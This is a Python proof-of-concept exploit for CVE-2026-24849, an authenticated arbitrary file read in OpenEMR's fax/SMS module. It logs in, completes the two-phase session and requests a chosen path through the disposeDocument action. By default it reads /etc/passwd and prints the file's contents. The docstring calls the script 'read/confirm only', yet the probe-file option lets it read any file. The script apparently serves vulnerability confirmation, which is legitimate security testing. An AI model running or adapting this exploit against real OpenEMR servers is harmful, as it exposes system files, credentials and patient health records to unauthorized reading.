#!/usr/bin/env python3
"""
CVE-2026-24849 - OpenEMR < 7.0.4 Authenticated Arbitrary File Read (read/confirm only)

Fax/SMS (oe-module-faxsms) EtherFaxActions/RCFaxClient::disposeDocument() reads the
request parameter `file_path` (snake_case) and passes it to readfile() with no path
canonicalisation or authorization check beyond a valid session.

Ground-truth request (verified against the 7.0.3.4 build):
    GET /interface/modules/custom_modules/oe-module-faxsms/index.php
        ?site=<site>&type=fax&_ACTION_COMMAND=disposeDocument&file_path=<path>&action=download
  - `_ACTION_COMMAND` and `type` are read from $_GET (getQuery); `file_path`/`action`
    from $_REQUEST. All sent as GET query params.
  - Session nuance (7.0.3): the login POST 302s to main.php?token_main=...; the session
    is NOT finalized until that exact redirect URL (with token_main) is fetched.

Read/confirm only: issues a single GET and confirms the /etc/passwd root line. Never
writes, deletes, uploads or executes.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import sys

try:
    import requests
    from urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit(3)

FAXSMS = "/interface/modules/custom_modules/oe-module-faxsms/index.php"
CONFIRM = "root:x:0:0"


def login(sess, base, site, user, password):
    """Establish a finalized OpenEMR session (7.0.3 two-phase login)."""
    sess.get(base + "/interface/login/login.php", params={"site": site},
             timeout=20, verify=False)
    r = sess.post(base + "/interface/main/main_screen.php",
                  params={"auth": "login", "site": site},
                  data={"new_login_session_management": "1", "authProvider": "Default",
                        "authUser": user, "clearPass": password, "languageChoice": "1"},
                  timeout=20, verify=False, allow_redirects=False)
    # Follow the token_main redirect to FINALIZE the session (required on 7.0.3).
    loc = r.headers.get("Location", "")
    if "token_main" not in loc:
        return False
    if loc.startswith("/"):
        loc = base + loc
    sess.get(loc, timeout=20, verify=False)
    return True


def read_file(sess, base, site, remote_path):
    r = sess.get(base + FAXSMS, params={
        "site": site, "type": "fax", "_ACTION_COMMAND": "disposeDocument",
        "file_path": remote_path, "action": "download"}, timeout=20, verify=False)
    return r.text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="/etc/passwd")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = requests.Session()
    sess.headers.update({"User-Agent": "AMENDER"})

    try:
        if not login(sess, base, args.site, args.user, args.password):
            print("[-] Login failed (no token_main redirect) - check credentials/site.")
            return 2
        body = read_file(sess, base, args.site, args.probe_file)
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    if CONFIRM in body:
        print("[+] CVE-2026-24849 CONFIRMED - arbitrary file read of %s:" % args.probe_file)
        print(body if body.endswith("\n") else body + "\n")
        return 0
    if "session timeout" in body or "login_screen.php" in body:
        print("[-] Session not authenticated on the module endpoint.")
    else:
        print("[-] Not confirmed; response head: %r" % body[:200])
    return 2


if __name__ == "__main__":
    sys.exit(main())
